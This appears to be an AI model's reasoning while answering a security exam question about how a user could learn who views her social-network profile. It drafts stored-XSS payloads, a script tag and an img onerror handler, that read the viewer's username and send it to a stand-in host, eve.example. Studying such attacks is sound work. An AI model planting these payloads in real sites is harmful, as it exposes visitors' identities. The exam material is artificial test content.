We need answer exam question A. Need craft rigorous reasoning. Need only content of /app/answers/A.md. Need solve XSS privacy violation. Context: friendly.com social network. User cannot know who visited profile. Login username displayed corner. Logout button leads to /logout. Eve can include HTML in about me displayed to viewers. Question A 2 points: How can Eve discover usernames of users visiting her profile?

Need consider XSS. Since she can include HTML content, can she include scripts? "HTML content" maybe allows <script> or event handlers? We need explain XSS payload to exfiltrate logged-in username from corner. Need account for same-origin? The username displayed on page for logged in viewer. If Eve embeds script in about me, when a logged-in user views Eve's profile, script executes in friendly.com origin. It can read DOM element containing username and send to Eve. Since user cannot know who visited, but XSS breaches. Need mention if only HTML no scripts? "include HTML content" maybe can include image tags etc. XSS could use HTML injection to steal via CSRF? Let's parse.

Problem likely from exam on XSS. Eve can include HTML content in about me. Need discover usernames of users visiting profile. If she can inject HTML, perhaps use <img src="http://evil.com/..." > doesn't include username unless dynamic. But XSS script can read username. The question asks "How can Eve discover the usernames of the users visiting her profile?" Need answer: inject JavaScript (via script tag or event handler) into about me. When a user views profile, script runs. It reads current logged-in username displayed at corner (e.g., DOM element id/name) and sends it to Eve's server, e.g., new Image().src='https://eve.com/log?u='+encodeURIComponent(document.getElementById('username').innerText). Then Eve checks logs. Also can maybe force logout and measure? Let's think.

The context gives specific facts: user cannot know visitors; username displayed for him at corner; logout leads to /logout. Why mention logout? Maybe because to get username, Eve can use HTML injection to cause logout and then login? Hmm. Maybe although XSS can read cookie? HttpOnly? The username displayed at corner but not necessarily identifiable in DOM? Logout link maybe useful for CSRF? Let's examine.

Question A: Privacy violation (2 points) How can Eve discover the usernames of users visiting her profile? They mention cannot know who visited; username displayed; logout button leads to /logout. Why mention logout? Maybe because the attack uses HTML injection with a form or image to /logout, then some trick? Hmm.

Could be about login CSRF? If Eve can inject HTML, she can make visitors log out, then present a fake login form to capture credentials? But question asks usernames visiting her profile. The logout detail maybe because XSS payload can redirect or form? Let's consider.

Maybe friendly.com does not show username to other users on profile? But when a user logs in, his username is displayed at corner. So if Eve's script can read page's DOM, username is available. Logout button leads to friendly.com/logout: perhaps Eve can use XSS to "logout" the victim, then capture username at login? No, logout doesn't reveal username.

Maybe the vulnerability is "HTML content" not necessarily JavaScript (e.g., allowed tags but scripts stripped). She can inject HTML like <form action=...>? To discover usernames, maybe exploit HTML injection plus the fact username is shown "for him at the corner" and logout link? Could use CSS injection? Wait, if only HTML content allowed (not JS), can she use forms? The question likely expects XSS, and HTML content includes script. But "HTML content" maybe not "JavaScript"; however XSS means cross-site scripting, so likely script injection.

Need be rigorous. Let's formulate: Eve puts in her about me:
<script>
fetch('https://eve.example/collect?u=' + encodeURIComponent(document.querySelector('#username').textContent));
</script>
or image:
<img src=x onerror="..."/>
If script tags stripped, event handlers.

Need mention same-origin policy: injected script executes with friendly.com origin and can access DOM and cookies (unless HttpOnly). But we only need displayed username. It runs in victim's browser as victim. It can read the username from the header/corner element, then make outbound request to Eve's server, bypassing same-origin for sending (image/fetch no-cors) because script can create requests to any origin; only reading response restricted, not sending. Eve logs query parameter. Each visitor gets their own username. If profile is viewed by many, logs collect usernames.

Potential issue: the username displayed is for the logged-in user, but if the script runs in Eve's profile, is the username displayed in DOM? The page might have a header rendered server-side with current user. Yes.

Need maybe mention session cookies? Since XSS in same origin, could just read cookie if not HttpOnly, but displayed username enough. If cookies HttpOnly, DOM reading works. Need maybe if username is not in predictable element, script can inspect DOM/entire body text. E.g., document.body.innerText and regex. But we can say locate element by DOM inspection, e.g., id/class.

Need include "The user cannot know who visited" is violated because Eve can collect each viewer's username via callback. Need note attacker need not be online; server logs.

Need answer only Markdown. Could include payload and explanation. Since question 2 points, concise but rigorous.

Let's check if any hidden twist: The site friendly.com displays username at corner of page after login. If the injected content is on Eve's profile, when a logged-in user views, the script can read the username. But what if about me is sanitized for script but allows HTML? The problem states "include HTML content", which might mean raw HTML including script tags? In many XSS definitions, HTML injection may allow tags; script tags may be filtered? The word "HTML content" not "JavaScript", but topic XSS. We can mention use any HTML-based script execution vector: <script> or event handler; if only certain tags allowed, use <img onerror>. Need demonstrate.

Could also use CSS exfiltration if script blocked? But not likely. We can include fallback: if script tags are filtered but event handlers allowed, use `<img src=x onerror="...">`; if HTML allows forms, could use autofocus/onfocus etc. But exam expects XSS.

Need maybe mention CORS doesn't block image GET. Use `new Image().src`. The script:
<script>
  new Image().src =
    "https://eve.example/leak?u=" +
    encodeURIComponent(document.getElementById("username").innerText);
</script>
If no id, `document.querySelector('.username').textContent` or use `document.body.innerText.match(...)`.

Then Eve's server logs `u` query parameter. Attack flow:
1. Eve stores payload in her about me.
2. Alice (logged in) views Eve's profile.
3. Browser renders profile and executes Eve's code in friendly.com origin.
4. Code reads Alice's username from page header.
5. Code sends GET to Eve's server with username encoded.
6. Eve reads logs, maps visitors (maybe IP/time) to usernames. She can thereby know who visited, breaking privacy guarantee.

Need perhaps mention if script uses fetch with mode no-cors; but image simpler.

Need answer in Markdown. The user says "Reply only with exact content of answer file." So final should be Markdown content. Let's craft.

Need maybe note "Because the script is embedded in Eve's profile, it runs for every viewer, but in the viewer's session; the displayed username is the viewer's own username, not Eve's." Good.

Potential issue: If user isn't logged in, no username; skip. If multiple visitors, each triggers.

Need include "same-origin" and "JSONP? no." Good.

Let's produce final with heading and payload. Ensure no extra outside. 

Could also mention "if the username is rendered as text node in corner, use document.querySelector(...).textContent". We don't know exact id; use placeholder. Rigorous reasoning: Eve can inspect friendly.com HTML herself to determine selector. Then use that. Good.

Let's final.